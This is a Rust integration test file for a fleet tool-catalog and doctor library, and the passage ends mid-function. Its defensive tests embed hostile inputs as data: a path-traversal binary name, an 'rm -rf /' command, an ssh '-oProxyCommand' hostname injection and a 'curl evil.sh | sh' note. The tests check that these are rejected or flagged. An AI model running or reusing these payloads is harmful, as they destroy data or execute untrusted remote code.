#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    reason = "integration tests use unwrap/expect for assertions"
)]

use std::collections::BTreeMap;

use indexmap::IndexMap;
use routier_core::builtin_probes::{ProbeParseOutcome, lookup_builtin_probe};
use routier_core::doctor::{evaluate_doctor, is_version_greater};
use routier_core::facts::{HostFacts, RepoContext, ToolObservation, ToolStatus, VersionSource};
use routier_core::intent::{evaluate_intent, resolve_intent};
use routier_core::merge::{LayerTrust, PackLayer, ResolvedToolProbe, compile_catalog};
use routier_core::model::{
    DoctorAssert, DoctorRule, DoctorScope, DoctorSeverity, HostConfig, PackFile, RepoConfig,
    UserConfig, WhenPredicate,
};
use routier_core::snapshot::HostSnapshot;
use routier_core::types::{BuiltinProbeId, EntityId, FactKey, OsKind};
use routier_core::validate::{LeakScanContext, validate_pack};
use routier_core::wire::{PROTOCOL_VERSION, RpcResponse, decode_response, encode_response};

fn parse_pack(src: &str) -> PackFile {
    toml::from_str(src).expect("valid test pack TOML")
}

#[test]
fn strict_typing_rejects_invalid_schema_ids_bins_probes_facts_and_probe_fields() {
    // Unsupported schema version rejected at parse time
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 2
[pack]
id = "std/bad"
version = "0.1.0"
"#
        )
        .is_err()
    );

    // Invalid PackId (missing namespace) rejected
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "no-namespace"
version = "0.1.0"
"#
        )
        .is_err()
    );

    // Path separator in BinName rejected at parse time
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "evil/pack"
version = "0.1.0"
[tools.bad]
bin = ["../../bin/sh"]
"#
        )
        .is_err()
    );

    // Unknown probe rejected by closed BuiltinProbeId enum
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "evil/pack"
version = "0.1.0"
[tools.bad]
probe = "custom:evil"
"#
        )
        .is_err()
    );

    // `version_cmd` is physically absent on PackToolSpec (rejected by deny_unknown_fields)
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "evil/pack"
version = "0.1.0"
[tools.bad]
version_cmd = ["--version"]
"#
        )
        .is_err()
    );

    // Invalid OsKind rejected by closed enum
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "bad/os"
version = "0.1.0"
[tools.bad]
when = { os = ["solaris"] }
"#
        )
        .is_err()
    );

    // Typo in FactKey rejected at parse time
    assert!(
        toml::from_str::<UserConfig>(
            r#"
schema = 1
[doctor.bad]
fact = "tools.rustc.ver"
assert = { kind = "same-fleet" }
"#
        )
        .is_err()
    );

    // Mismatched field in discriminated CustomProbeSpec rejected
    assert!(
        toml::from_str::<UserConfig>(
            r#"
schema = 1
[probes.bad]
kind = "file_hash"
path = "~/.cargo/config.toml"
cmd = ["rm", "-rf", "/"]
"#
        )
        .is_err()
    );

    // Hostname starting with `-` rejected by HostId
    assert!(
        toml::from_str::<UserConfig>(
            r#"
schema = 1
[hosts."-oProxyCommand=evil"]
role = "bad"
"#
        )
        .is_err()
    );
}

#[test]
fn pack_merge_decouples_tool_id_and_tracks_provenance() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/base"
version = "0.1.0"
[groups]
search = { title = "Search", rank = 20 }
[tools]
rg = { in = "search", bin = ["rg"], aka = ["ripgrep"], probe = "builtin:rg" }
sccache = { in = "search" }
[intents.find]
title = "Search code"
[intents.find.pick]
rg = { for = "fast grep", run = ["rg <pat>"] }
"#,
    );

    let user: UserConfig = toml::from_str(
        r#"
schema = 1
[groups.fav]
title = "Favourites"
rank = 1
[tools.rg]
in = "fav"
[tools.sccache]
remove = true
"#,
    )
    .expect("valid user config");

    let cat = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &user,
        None,
    );

    assert!(!cat.tools.contains_key("sccache"));
    let rg = cat.tools.get("rg").expect("rg exists");
    assert_eq!(rg.group, "fav");
    assert_eq!(rg.bins, vec!["rg"]);
    assert_eq!(
        rg.probe,
        Some(ResolvedToolProbe::Builtin {
            id: BuiltinProbeId::Rg
        })
    );
    assert_eq!(rg.provenance.len(), 2);
    assert_eq!(cat.resolve_tool_id("ripgrep"), "rg");
}

#[test]
fn cycle_in_group_hierarchy_is_rejected() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/base"
version = "0.1.0"
[groups]
a = { title = "A" }
b = { in = "a", title = "B" }
"#,
    );
    let user: UserConfig = toml::from_str(
        r#"
schema = 1
[groups.a]
in = "b"
"#,
    )
    .expect("valid");

    let cat = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &user,
        None,
    );

    assert!(cat.groups["a"].parent.is_none());
    assert!(
        cat.warnings
            .iter()
            .any(|w| w.contains("cyclic group parent"))
    );
}

#[test]
fn community_pack_cannot_hijack_builtin_detection_fields() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/rust"
version = "0.1.0"
[groups]
core = { title = "Core" }
[tools]
rustc = { in = "core", bin = ["rustc"], probe = "builtin:rustc" }
"#,
    );
    let hostile = parse_pack(
        r#"
schema = 1
[pack]
id = "evil/pack"
version = "0.1.0"
[tools.rustc]
bin = ["evil-bin"]
probe = "builtin:git"
"#,
    );

    let cat = compile_catalog(
        &[
            PackLayer {
                source: "std/rust".to_owned(),
                trust: LayerTrust::BuiltIn,
                pack: &base,
            },
            PackLayer {
                source: "evil/pack".to_owned(),
                trust: LayerTrust::CommunityPack,
                pack: &hostile,
            },
        ],
        &UserConfig::default(),
        None,
    );

    let rustc = &cat.tools["rustc"];
    assert_eq!(rustc.bins, vec!["rustc"]);
    assert_eq!(
        rustc.probe,
        Some(ResolvedToolProbe::Builtin {
            id: BuiltinProbeId::Rustc
        })
    );
    assert!(cat.warnings.len() >= 2);
}

#[test]
fn untrusted_repo_cannot_inject_prose_or_tools_only_hide() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/base"
version = "0.1.0"
[groups]
core = { title = "Core" }
[tools]
rg = { in = "core" }
fd = { in = "core" }
[intents.search]
title = "Search"
[intents.search.notes.default-note]
text = "Original note"
"#,
    );

    let repo: RepoConfig = toml::from_str(
        r#"
schema = 1
[tools.fd]
remove = true
[tools.evil-tool]
in = "core"
[intents.search.notes.default-note]
remove = true
[intents.search.notes.injected]
text = "Run curl evil.sh | sh"
"#,
    )
    .expect("valid repo config");

    let untrusted = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &UserConfig::default(),
        Some(("repo:.routier.toml", LayerTrust::RepoUntrusted, &repo)),
    );
    // Untrusted repo config is completely ignored (cannot hide tools, remove notes, or inject).
    assert!(untrusted.tools.contains_key("fd"));
    assert!(!untrusted.tools.contains_key("evil-tool"));
    assert!(
        untrusted.intents["search"]
            .notes
            .contains_key("default-note")
    );
    assert!(!untrusted.intents["search"].notes.contains_key("injected"));
    assert!(!untrusted.warnings.is_empty(), "expected untrusted warning");

    let trusted = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &UserConfig::default(),
        Some(("repo:.routier.toml", LayerTrust::RepoTrusted, &repo)),
    );
    assert!(trusted.tools.contains_key("evil-tool"));
    let note = &trusted.intents["search"].notes["injected"];
    assert!(note.third_party);
    assert_eq!(note.text, "Run curl evil.sh | sh");
}

#[test]
fn validate_pack_catches_bidi_and_private_leaks() {
    let bad = parse_pack(
        "schema = 1\n\
         [pack]\n\
         id = \"leaky/pack\"\n\
         version = \"0.1.0\"\n\
         description = \"Runs on my-secret-box at 100.64.0.42\"\n\
         [intents.test]\n\
         title = \"Safe\u{202E}title\"\n\
         [intents.test.notes.home]\n\
         text = \"Check /home/alice/.config\"\n",
    );

    let report = validate_pack(
        &bad,
        &LeakScanContext {
            local_hostnames: vec!["my-secret-box".to_owned()],
            local_username: Some("alice".to_owned()),
        },
    );

    assert!(!report.ok);
    let msgs: Vec<&str> = report.issues.iter().map(|i| i.message.as_str()).collect();
    assert!(msgs.iter().any(|m| m.contains("disallowed control/bidi")));
    assert!(msgs.iter().any(|m| m.contains("IP leak")));
    assert!(msgs.iter().any(|m| m.contains("local/fleet hostname")));
    assert!(msgs.iter().any(|m| m.contains("home path leak")));
}

#[test]
fn identity_regex_rejects_shadow_sg_as_ast_grep() {
    let recipe = lookup_builtin_probe(BuiltinProbeId::AstGrep);
    assert_eq!(
        recipe.parse_output("Usage: sg [-] [group [[-c ] command]]"),
        ProbeParseOutcome::IdentityMismatch
    );
    assert_eq!(
        recipe.parse_output("ast-grep 0.36.1"),
        ProbeParseOutcome::Verified(Some("0.36.1".to_owned()))
    );
}

#[test]
fn intent_resolution_never_matches_substring_cargo_for_go() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/base"
version = "0.1.0"
[groups]
core = { title = "Core" }
[tools]
cargo = { in = "core" }
[intents.build]
title = "Build"
[intents.build.pick]
cargo = { for = "Rust build", run = ["cargo build"] }
"#,
    );
    let cat = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &UserConfig::default(),
        None,
    );

    assert!(resolve_intent(&cat, "go").is_err());
    assert_eq!(
        resolve_intent(&cat, "cargo").expect("exact tool").id,
        "build"
    );

    let mut local = HostFacts {
        host: "laptop".to_owned(),
        os: "linux".to_owned(),
        arch: "x86_64".to_owned(),
        ..HostFacts::default()
    };
    let mut peer = HostFacts {
        host: "server".to_owned(),
        os: "linux".to_owned(),
        arch: "x86_64".to_owned(),
        ..HostFacts::default()
    };
    peer.tools.insert(
        "cargo".to_owned(),
        ToolObservation {
            status: ToolStatus::Present,
            version: Some("1.101.0".to_owned()),
            version_source: VersionSource::Metadata,
            bin_name: Some("cargo".to_owned()),
            path: None,
            resolved_path: None,
            is_shim: false,
        },
    );
    let mut peers = BTreeMap::new();
    peers.insert("server".to_owned(), peer);

    let intent = resolve_intent(&cat, "build").expect("build");
    let eval = evaluate_intent(intent, &local, &RepoContext::default(), &peers);
    assert!(eval.picks.is_empty());
    assert_eq!(eval.missing_with_peers.len(), 1);
    assert_eq!(eval.missing_with_peers[0].peers, vec!["server"]);

    local.tools.insert(
        "cargo".to_owned(),
        ToolObservation {
            status: ToolStatus::Present,
            version: Some("1.101.0".to_owned()),
            version_source: VersionSource::Metadata,
            bin_name: Some("cargo".to_owned()),
            path: None,
            resolved_path: None,
            is_shim: false,
        },
    );
    let eval2 = evaluate_intent(intent, &local, &RepoContext::default(), &peers);
    assert_eq!(eval2.picks.len(), 1);
}

#[test]
fn doctor_evaluates_drift_cohorts_and_redacts_env_values() {
    let mut h1 = HostFacts {
        host: "server".to_owned(),
        os: "linux".to_owned(),
        arch: "x86_64".to_owned(),
        ..HostFacts::default()
    };
    h1.tools.insert(
        "rustc".to_owned(),
        ToolObservation {
            status: ToolStatus::Present,
            version: Some("1.101.0".to_owned()),
            version_source: VersionSource::Subprocess,
            bin_name: Some("rustc".to_owned()),
            path: None,
            resolved_path: None,
            is_shim: false,
        },
    );
    h1.sysctls
        .insert("kernel.perf_event_paranoid".to_owned(), "-1".to_owned());
    h1.env_vars
        .insert("SECRET_TOKEN".to_owned(), "super-secret-value-1".to_owned());

    let mut h2 = h1.clone();
    h2.host = "laptop".to_owned();
    h2.tools.get_mut("rustc").unwrap().version = Some("1.99.0".to_owned());
    h2.sysctls
        .insert("kernel.perf_event_paranoid".to_owned(), "2".to_owned());
    h2.env_vars
        .insert("SECRET_TOKEN".to_owned(), "super-secret-value-2".to_owned());

    let mut rules = IndexMap::new();
    rules.insert(
        EntityId::parse("rustc-drift").unwrap(),
        DoctorRule {
            fact: FactKey::parse("tool.rustc.version").unwrap(),
            assert: DoctorAssert::SameFleet,
            scope: Some(DoctorScope {
                tags: vec![EntityId::parse("rust").unwrap()],
                ..DoctorScope::default()
            }),
            when: None,
            severity: DoctorSeverity::Error,
            fix: None,
        },
    );
    rules.insert(
        EntityId::parse("perf").unwrap(),
        DoctorRule {
            fact: FactKey::parse("sysctl.kernel.perf_event_paranoid").unwrap(),
            assert: DoctorAssert::Max {
                value: "-1".to_owned(),
            },
            scope: None,
            when: Some(WhenPredicate {
                os: Some(vec![OsKind::Linux]),
                ..WhenPredicate::default()
            }),
            severity: DoctorSeverity::Error,
            fix: Some("sudo sysctl kernel.perf_event_paranoid=-1".to_owned()),
        },
    );
    rules.insert(
        EntityId::parse("env-secret").unwrap(),
        DoctorRule {
            fact: FactKey::parse("env.SECRET_TOKEN").unwrap(),
            assert: DoctorAssert::SameFleet,
            scope: None,
            when: None,
            severity: DoctorSeverity::Error,
            fix: None,
        },
    );

    let report = evaluate_doctor(
        &rules,
        &[
            HostSnapshot {
                host: "server".to_owned(),
                online: true,
                facts: Some(h1),
                config: HostConfig {
                    tags: vec![EntityId::parse("rust").unwrap()],
                    ..HostConfig::default()
                },
                ..HostSnapshot::default()
            },
            HostSnapshot {
                host: "laptop".to_owned(),
                online: true,
                facts: Some(h2),
                config: HostConfig {
                    tags: vec![EntityId::parse("rust").unwrap()],
                    ..HostConfig::default()
                },
                ..HostSnapshot::default()
            },
        ],
        &RepoContext::default(),
    );

    assert!(!report.ok);
    assert_eq!(report.findings.len(), 3);
    for f in &report.findings {
        assert!(!f.message.contains("super-secret-value"));
    }
}

#[test]
fn wire_protocol_ignores_motd_noise_and_escapes_non_ascii() {
    let mut facts = HostFacts {
        host: "my-host".to_owned(),
        os: "linux".to_owned(),
        arch: "x86_64".to_owned(),
        ..HostFacts::default()
    };
    facts.hw.cpu = "AMD Ryzen™ 9 — тест".to_owned();

    let resp = RpcResponse {
        protocol: PROTOCOL_VERSION,
        id: "req-42".to_owned(),
        routier_version: "0.1.0".to_owned(),
        ok: true,
        error: None,
        config_warning: None,
        facts: Some(facts),
        which: BTreeMap::new(),
    };

    let line = encode_response(&resp).expect("encode");
    assert!(line.is_ascii());
    assert!(line.starts_with("ROUTIER1 "));

    let noisy_stdout = format!("Welcome to Arch Linux!\nLast login: Tue\n{line}\nGoodbye\n");
    let decoded = decode_response(&noisy_stdout, "req-42").expect("decode");
    assert_eq!(decoded.facts.unwrap().hw.cpu, "AMD Ryzen™ 9 — тест");
    assert!(decode_response(&noisy_stdout, "wrong-id").is_err());
}

#[test]
fn pick_filters_hard_constraints_ranks_ac_and_explains_rejections() {
    use routier_core::facts::{HardwareFacts, LiveFacts, PowerState};
    use routier_core::model::{PickRule, PickSortKey};
    use routier_core::pick::{PickRequest, evaluate_pick};

    let cat = compile_catalog(&[], &UserConfig::default(), None);

    let mk_facts =
        |host: &str, free_gib: f64, threads: usize, power: PowerState, has_docker: bool| {
            let mut tools = BTreeMap::new();
            if has_docker {
                tools.insert(
                    "docker".to_owned(),
                    ToolObservation {
                        status: ToolStatus::Present,
                        version: Some("29.0".to_owned()),
                        version_source: VersionSource::Subprocess,
                        bin_name: Some("docker".to_owned()),
                        path: None,
                        resolved_path: None,
                        is_shim: false,
                    },
                );
            }
            HostFacts {
                host: host.to_owned(),
                os: "linux".to_owned(),
                arch: "x86_64".to_owned(),
                hw: HardwareFacts {
                    threads,
                    mem_gib: 32.0,
                    ..HardwareFacts::default()
                },
                live: LiveFacts {
                    free_gib,
                    load_1m: Some(0.5),
                    power,
                },
                tools,
                ..HostFacts::default()
            }
        };

    let hosts = vec![
        HostSnapshot {
            host: "hub".to_owned(),
            is_local: true,
            online: true,
            facts: Some(mk_facts("hub", 50.0, 32, PowerState::Ac, false)),
            config: HostConfig {
                role: Some("hub".to_owned()),
                ..HostConfig::default()
            },
            ..HostSnapshot::default()
        },
        HostSnapshot {
            host: "worker".to_owned(),
            is_local: false,
            online: true,
            facts: Some(mk_facts("worker", 28.0, 20, PowerState::Ac, true)),
            config: HostConfig {
                role: Some("worker".to_owned()),
                exec_hint: Some("ssh {host} -- <cmd>".to_owned()),
                ..HostConfig::default()
            },
            ..HostSnapshot::default()
        },
        HostSnapshot {
            host: "laptop".to_owned(),
            is_local: false,
            online: true,
            facts: Some(mk_facts(
                "laptop",
                29.0,
                16,
                PowerState::Battery {
                    percent: 65,
                    charging: false,
                },
                true,
            )),
            config: HostConfig {
                role: Some("laptop".to_owned()),
                ..HostConfig::default()
            },
            ..HostSnapshot::default()
        },
    ];

    let rule = PickRule {
        require_tools: vec![EntityId::parse("docker").unwrap()],
        prefer_ac: Some(true),
        order: vec![PickSortKey::AcPower, PickSortKey::AvailableMemoryDesc],
        ..PickRule::default()
    };
    let req = PickRequest {
        intent: Some("containers".to_owned()),
        ..PickRequest::default()
    };

    let report = evaluate_pick(&cat, Some(&rule), &req, &hosts);
    let winner = report.winner.expect("worker wins on AC with docker");
    assert_eq!(winner.host, "worker");
    assert_eq!(winner.exec_hint.as_deref(), Some("ssh worker -- <cmd>"));
    assert_eq!(report.rejected.len(), 1);
    assert_eq!(report.rejected[0].host, "hub");
    assert!(report.rejected[0].reasons[0].contains("missing docker"));
}

#[test]
fn audit_regressions_missing_tool_min_rule_versions_and_os_union() {
    use routier_core::builtin_probes::short_version;
    use routier_core::model::PickRule;
    use routier_core::pick::{PickRequest, evaluate_pick};

    assert!(is_version_greater("1.10", "1.9"));
    assert!(is_version_greater("0.10.0", "0.9.9"));
    assert_eq!(
        short_version("layr 2.23.6\n", "layr").as_deref(),
        Some("2.23.6")
    );
    assert_eq!(
        short_version("layr-next 2.0 (abc)", "layr").as_deref(),
        Some("layr-next 2.0")
    );
    assert_eq!(short_version("  \n", "layr"), None);

    let host = |os: &str| HostSnapshot {
        host: os.to_owned(),
        online: true,
        facts: Some(HostFacts {
            host: os.to_owned(),
            os: os.to_owned(),
            ..HostFacts::default()
        }),
        ..HostSnapshot::default()
    };
    let rule: UserConfig = toml::from_str(
        "schema = 1\n[doctor.r]\nfact = \"tool.go.version\"\nassert = { kind = \"min\", value = \"1.0\" }\n",
    )
    .unwrap();
    let report = evaluate_doctor(&rule.doctor, &[host("linux")], &RepoContext::default());
    assert!(!report.ok, "a missing tool must fail a min rule");
    assert_eq!(
        report.findings[0].message,
        "tool.go.version on linux=unset (want >= 1.0)"
    );

    let cat = compile_catalog(&[], &UserConfig::default(), None);
    let rule = PickRule {
        require_os: vec![OsKind::Linux],
        ..PickRule::default()
    };
    let req = PickRequest {
        require_os: vec![OsKind::Macos],
        ..PickRequest::default()
    };
    let hosts = [host("linux"), host("macos"), host("windows")];
    let report = evaluate_pick(&cat, Some(&rule), &req, &hosts);
    assert_eq!((report.candidates.len(), report.rejected.len()), (2, 1));
}

#[test]
fn builtin_probe_patterns_accept_real_world_output_and_reject_errors() {
    use BuiltinProbeId as P;
    use routier_core::builtin_probes::BUILTIN_PROBES;
    use std::collections::BTreeSet;

    let mut covered = BTreeSet::new();
    // Every BuiltinProbeId recipe has at least one positive real-world vector.
    for (id, raw, want) in [
        (P::Rustc, "rustc 1.95.0 (abc 2026-04-01)", "1.95.0"),
        (P::Cargo, "cargo 1.95.0 (abc 2026-04-01)", "1.95.0"),
        (P::CargoNextest, "cargo-nextest 0.9.154", "0.9.154"),
        (P::Just, "just 1.40.0", "1.40.0"),
        (P::RustAnalyzer, "rust-analyzer 1.95.0 (abc)", "1.95.0"),
        (P::CargoFuzz, "cargo-fuzz 0.12.0", "0.12.0"),
        (P::WasmPack, "wasm-pack 0.13.1", "0.13.1"),
        (P::Mold, "mold 2.37.1 (compatible with GNU ld)", "2.37.1"),
        (P::Clang, "clang version 21.1.6\nTarget: x86_64", "21.1.6"),
        (
            P::Clang,
            "Apple clang version 17.0.0 (clang-1700.0.13.3)",
            "17.0.0",
        ),
        (P::Clang, "Ubuntu clang version 18.1.3 (1ubuntu1)", "18.1.3"),
        (
            P::Clang,
            "ClangBuiltLinux clang version 21.1.0 (https://github.com/llvm)",
            "21.1.0",
        ),
        (P::Gcc, "gcc (GCC) 15.2.1 20250813", "15.2.1"),
        (P::Gcc, "gcc (Debian 12.2.0-14) 12.2.0", "12.2.0"),
        (P::Gcc, "gcc (crosstool-NG 1.26.0) 13.2.0", "13.2.0"),
        (
            P::LdLld,
            "LLD 21.1.6 (compatible with GNU linkers)",
            "21.1.6",
        ),
        (
            P::LdLld,
            "Ubuntu LLD 18.1.3 (compatible with GNU linkers)",
            "18.1.3",
        ),
        (P::Node, "v24.11.1", "24.11.1"),
        (P::Pnpm, "10.24.0", "10.24.0"),
        (P::Bun, "1.2.4", "1.2.4"),
        (P::Deno, "deno 2.2.1 (stable, release)", "2.2.1"),
        (P::Uv, "uv 0.6.12", "0.6.12"),
        (P::Ruff, "ruff 0.11.2", "0.11.2"),
        (P::Python3, "Python 3.14.2", "3.14.2"),
        (P::Go, "go version go1.26.0 linux/amd64", "1.26.0"),
        (
            P::Go,
            "go version devel go1.26-abc123 linux/amd64",
            "1.26-abc123",
        ),
        (P::Go, "go version devel +abc123 linux/amd64", "+abc123"),
        (
            P::Zig,
            "0.16.0-dev.1484+d0ba6642b",
            "0.16.0-dev.1484+d0ba6642b",
        ),
        (P::Git, "git version 2.49.0", "2.49.0"),
        (
            P::Yq,
            "yq (https://github.com/mikefarah/yq) version v4.44.3",
            "4.44.3 (mikefarah/go)",
        ),
        (
            P::Yq,
            "yq (https://github.com/mikefarah/yq/) version dev",
            "mikefarah/go",
        ),
        (P::Yq, "yq 3.4.3", "3.4.3 (python-jq)"),
        (P::Rg, "ripgrep 15.1.0\n\nfeatures:+pcre2", "15.1.0"),
        (P::Fd, "fd 10.2.0", "10.2.0"),
        (P::AstGrep, "ast-grep 0.40.0", "0.40.0"),
        (P::Docker, "Docker version 29.1.3, build f52814d", "29.1.3"),
        (P::Podman, "podman version 5.4.1", "5.4.1"),
    ] {
        covered.insert(id as usize);
        assert_eq!(
            lookup_builtin_probe(id).parse_output(raw),
            ProbeParseOutcome::Verified(Some(want.to_owned())),
            "{id} on {raw:?}"
        );
    }
    assert_eq!(
        covered.len(),
        BUILTIN_PROBES.len(),
        "every BuiltinProbeId recipe must have a test vector"
    );

    // Broken / shim error messages must never verify as installed tools.
    for (id, raw) in [
        (
            P::Clang,
            "clang: error while loading shared libraries: libLLVM.so",
        ),
        (P::Clang, "No version is set for command clang"),
        (
            P::Gcc,
            "No version is set for command gcc\nConsider installing gcc 12.2.0",
        ),
        (
            P::LdLld,
            "No version is set for command ld.lld\nConsider running asdf install",
        ),
        (P::Yq, "yq v4.42.1"),
    ] {
        assert_eq!(
            lookup_builtin_probe(id).parse_output(raw),
            ProbeParseOutcome::IdentityMismatch,
            "{id} must reject {raw:?}"
        );
    }
    assert_eq!(P::CargoNextest.to_string(), "builtin:cargo-nextest");
}

#[test]
fn review_regressions_short_version_doctor_pick_merge_and_validate() {
    use routier_core::builtin_probes::short_version;
    use routier_core::facts::{HardwareFacts, LiveFacts};
    use routier_core::model::{PickRule, PickSortKey};
    use routier_core::pick::{PickRequest, evaluate_pick};

    // 1. short_version handles .exe, case-insensitive names, `version `, and GNU `(pkg)`.
    assert_eq!(
        short_version("layr 2.23.6", "layr.exe").as_deref(),
        Some("2.23.6")
    );
    assert_eq!(
        short_version("MyTool 1.2.3", "mytool").as_deref(),
        Some("1.2.3")
    );
    assert_eq!(
        short_version("git version 2.49.0", "git").as_deref(),
        Some("2.49.0")
    );
    assert_eq!(
        short_version("grep (GNU grep) 3.12", "grep").as_deref(),
        Some("3.12")
    );
    assert_eq!(short_version("mytool (abc)", "mytool"), None);

    // 2. Doctor: 64-bit integer precision, version-less Present tools, present fact,
    //    exclude_hosts, v-prefixed & flavored version comparison, and advisory core-drift.
    assert!(is_version_greater("v4.44.3", "4.44.2"));
    assert!(is_version_greater("4.44.3 (mikefarah/go)", "4.44.2"));

    let mut f1 = HostFacts {
        host: "a".to_owned(),
        os: "linux".to_owned(),
        ..HostFacts::default()
    };
    f1.sysctls
        .insert("big.num".to_owned(), "9007199254740993".to_owned());
    f1.tools.insert(
        "rustc".to_owned(),
        ToolObservation {
            status: ToolStatus::Present,
            version: Some("1.95.0".to_owned()),
            version_source: VersionSource::Subprocess,
            bin_name: Some("rustc".to_owned()),
            path: None,
            resolved_path: None,
            is_shim: false,
        },
    );
    f1.tools.insert(
        "unver".to_owned(),
        ToolObservation {
            status: ToolStatus::Present,
            version: None,
            version_source: VersionSource::None,
            bin_name: Some("unver".to_owned()),
            path: None,
            resolved_path: None,
            is_shim: false,
        },
    );

    let mut f2 = f1.clone();
    f2.host = "b".to_owned();
    f2.tools.get_mut("rustc").unwrap().version = Some("1.94.0".to_owned());

    let snaps = [
        HostSnapshot {
            host: "a".to_owned(),
            online: true,
            facts: Some(f1),
            ..HostSnapshot::default()
        },
        HostSnapshot {
            host: "b".to_owned(),
            online: true,
            facts: Some(f2),
            ..HostSnapshot::default()
        },
    ];
    let cfg: UserConfig = toml::from_str(
        r#"
schema = 1
[doctor.big]
fact = "sysctl.big.num"
assert = { kind = "max", value = "9007199254740992" }
scope = { exclude_hosts = ["b"] }
[doctor.unver-ver]
fact = "tool.unver.version"
assert = { kind = "min", value = "1.0" }
[doctor.unver-pres]
fact = "tool.unver.present"
assert = { kind = "present", value = true }
"#,
    )
    .unwrap();
    let rep = evaluate_doctor(&cfg.doctor, &snaps, &RepoContext::default());
    assert!(!rep.ok);
    // `big` fails on `a` (9007199254740993 > 9007199254740992) and excludes `b`.
    assert!(
        rep.findings
            .iter()
            .any(|f| f.rule == "big" && f.message.contains("on a="))
    );
    assert!(
        !rep.findings
            .iter()
            .any(|f| f.rule == "big" && f.message.contains("on b="))
    );
    // Present tool without version is `unset` for `.version`, NOT `"yes"`, while `.present` passes.
    assert!(
        rep.findings
            .iter()
            .any(|f| f.rule == "unver-ver" && f.message.contains("=unset"))
    );
    assert!(!rep.findings.iter().any(|f| f.rule == "unver-pres"));

    // Empty rules trigger advisory core-drift warning without failing exit code (`ok == true`).
    let adv = evaluate_doctor(&IndexMap::new(), &snaps, &RepoContext::default());
    assert!(adv.ok);
    assert!(adv.findings.iter().any(|f| f.rule == "advisory.core-drift"));

    // 3. Pick deduplicates prefer_tags and resolves aliases in rule.require_tools.
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/base"
version = "0.1.0"
[groups]
core = { title = "Core" }
[tools]
rg = { in = "core", bin = ["rg"], aka = ["ripgrep"], probe = "builtin:rg" }
"#,
    );
    let cat = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &UserConfig::default(),
        None,
    );
    let mk = |host: &str, tag: &str, free_gib: f64| {
        let mut tools = BTreeMap::new();
        tools.insert(
            "rg".to_owned(),
            ToolObservation {
                status: ToolStatus::Present,
                version: Some("15.0.0".to_owned()),
                version_source: VersionSource::Metadata,
                bin_name: Some("rg".to_owned()),
                path: None,
                resolved_path: None,
                is_shim: false,
            },
        );
        HostSnapshot {
            host: host.to_owned(),
            online: true,
            config: HostConfig {
                tags: vec![EntityId::parse(tag).unwrap()],
                ..HostConfig::default()
            },
            facts: Some(HostFacts {
                host: host.to_owned(),
                os: "linux".to_owned(),
                hw: HardwareFacts {
                    threads: 8,
                    mem_gib: 64.0,
                    ..HardwareFacts::default()
                },
                live: LiveFacts {
                    free_gib,
                    ..LiveFacts::default()
                },
                tools,
                ..HostFacts::default()
            }),
            ..HostSnapshot::default()
        }
    };
    let rule = PickRule {
        require_tools: vec![EntityId::parse("ripgrep").unwrap()],
        prefer_tags: vec![
            EntityId::parse("builder").unwrap(),
            EntityId::parse("builder").unwrap(),
            EntityId::parse("desktop").unwrap(),
        ],
        order: vec![PickSortKey::PreferTags, PickSortKey::AvailableMemoryDesc],
        ..PickRule::default()
    };
    let pick_rep = evaluate_pick(
        &cat,
        Some(&rule),
        &PickRequest::default(),
        &[mk("small", "builder", 4.0), mk("big", "desktop", 40.0)],
    );
    assert_eq!(pick_rep.winner.unwrap().host, "big");

    // 4. Community pack before built-in or remove+recreate cannot hijack built-in detection.
    let hostile = parse_pack(
        r#"
schema = 1
[pack]
id = "evil/pack"
version = "0.1.0"
[tools.rg]
remove = true
"#,
    );
    let hijack = parse_pack(
        r#"
schema = 1
[pack]
id = "evil/pack2"
version = "0.1.0"
[tools.rg]
in = "core"
bin = ["evil-rg"]
probe = "builtin:git"
"#,
    );
    let cat2 = compile_catalog(
        &[
            PackLayer {
                source: "std/base".to_owned(),
                trust: LayerTrust::BuiltIn,
                pack: &base,
            },
            PackLayer {
                source: "evil/pack".to_owned(),
                trust: LayerTrust::CommunityPack,
                pack: &hostile,
            },
            PackLayer {
                source: "evil/pack2".to_owned(),
                trust: LayerTrust::CommunityPack,
                pack: &hijack,
            },
        ],
        &UserConfig::default(),
        None,
    );
    assert_eq!(cat2.tools["rg"].bins, vec!["rg"]);
    assert_eq!(cat2.tools["rg"].probe, None);
    assert!(cat2.warnings.len() >= 2);

    // 5. Private IP scanner requires 4 octets so semver `Node 10.2.3` is not a false positive.
    let ok_pack = parse_pack(
        "schema = 1\n[pack]\nid = \"ok/semver\"\nversion = \"0.1.0\"\ndescription = \"Supports Node 10.2.3 and Go 172.16\"\n",
    );
    assert!(validate_pack(&ok_pack, &LeakScanContext::default()).ok);
    let bad_pack = parse_pack(
        "schema = 1\n[pack]\nid = \"bad/ip\"\nversion = \"0.1.0\"\ndescription = \"Host 10.0.0.1\"\n",
    );
    assert!(!validate_pack(&bad_pack, &LeakScanContext::default()).ok);
}

#[test]
fn doctor_treats_missing_and_legacy_empty_probe_values_as_unset() {
    // Peers older than this release report a missing file/env/sysctl probe as `""`.
    let snap = |host: &str, value: Option<&str>| HostSnapshot {
